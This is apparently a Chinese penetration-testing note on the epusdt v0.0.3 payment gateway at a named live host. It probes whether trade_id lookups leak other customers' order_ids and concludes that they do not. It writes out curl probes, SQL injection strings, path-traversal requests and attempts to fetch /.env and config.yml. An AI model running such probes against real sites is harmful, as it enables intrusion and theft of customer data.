# epusdt v0.0.3 trade_id 匹配语义与其它匿名读面 —— 阴性收口

## 结论
1. `/pay/check-status/{trade_id}`、`/pay/checkout-counter/{trade_id}` 对 trade_id 做**精确字符串等值匹配**，无前缀/后缀/通配/编码/类型混淆/注入语义。
2. 网关**没有**任何其它匿名端点会回吐 trade_id→order_id 映射；配置/DB/运行时文件全部落 Echo 兜底 9B `Not Found`。
3. trade_id = YYYYMMDD(8) + unix秒(10) + 微秒(6) = 24 位，同秒候选 1e6，按 0.45 req/s 需约 26 天/秒窗 → **不能按时间窗枚举**。只有持他人 trade_id（支付链接/二维码/回跳地址）才可利用。

## 复现与判据（逐个变体，间隔 ≥2s）
```bash
B=http://pay.appleid5.com ; T=202611131794515816962782   # 自建待支付单的 trade_id
curl -s --noproxy '*' "$B/pay/check-status/$T"                # 200/150B  status_code=200, status=1   ← 阳性基线
curl -s --noproxy '*' "$B/pay/checkout-counter/$T"            # 200/16847B 含 order_id=<16位SN>      ← 阳性基线
# 以下全部 200/114B status_code=10008「订单不存在」（= 阴性基线同构）
for v in ${T%?} ${T%??} ${T:0:18} ${T:0:16} ${T:0:8} ${T:0:14} "$T%25" "$T*" "$T.json" "$T/" "0$T" "$T[]=1"; do
  curl -s --noproxy '*' "$B/pay/check-status/$v"; echo; done
# checkout-counter 侧：截尾1/6、%25、*、尾斜杠、T-1 → 全部 200/39B「不存在待支付订单或已过期！」
# 查询串形式（路由不存在）：/pay/check-status?trade_id=$T → 200/9B "Not Found"
# 注入：/pay/check-status/$T' OR '1'='1 → 10008；/pay/check-status/1' AND SLEEP(3)--  → 10008（无延时）
# 裸 %：/pay/check-status/20261113% → nginx 400 Bad Request/150B（% 在 nginx 层即拒，未到 app）
# POST 路径形式 → 200/18B "Method Not Allowed"；POST body trade_id= → 200/9B "Not Found"
```

## 端点矩阵（1 次/条）
| 路径 | 响应 |
|---|---|
| /api/v1/pay/info | 9B `Not Found` |
| /api/v1/order/{info,status,list} | 200/115B `{"status_code":401,"message":"签名认证错误"}`（组级中间件统一拦，不能区分路由真伪） |
| /api/v1/order/create, /pay/info, /pay/order, /pay/checkout, /pay/notify, /api/v1/pay/notify, /pay/reset-address/1 | 9B `Not Found` |
| /config.yml, /.env, /epusdt.db, /runtime/ | 9B `Not Found` |
| /static/../config.yml, /static/..%2f.env, /static/%2e%2e/config.yml | 9B `Not Found`（Echo static 已规范化） |
| **/static/ 与 /static/index.html** | **200/16837B = 未渲染收银台模板**，含 `{{.TradeId}}/{{.ActualAmount}}/{{.ExpirationTime}}/{{.RedirectUrl}}/{{.Token}}`，唯一 JS 轮询 `/pay/check-status/{{.TradeId}}`；无订单数据、无商户密钥、无收款地址 |

## 与 KB 1132（tuzifaka）的差异
- tuzifaka：尾部 `%` 返回同长 39B；本目标：裸 `%` 直接 nginx 400（说明前置 nginx 会拒非法 %-encoding，`%25` 可过但语义仍是精确匹配）。
- 本目标额外证否了 `/static/` 模板可作为数据源（只是模板原文）以及 `/pay/reset-address`（v0.0.3 无该路由）。

## 反向映射不可用
dujiaoka 的 `/pay/epusdt/epusdt/{order_sn}` 无鉴权、对任意已知 order_sn 会跳出一个 trade_id，但方向是 order_sn→trade_id，与「trade_id→他人真实 order_sn」相反，无增益。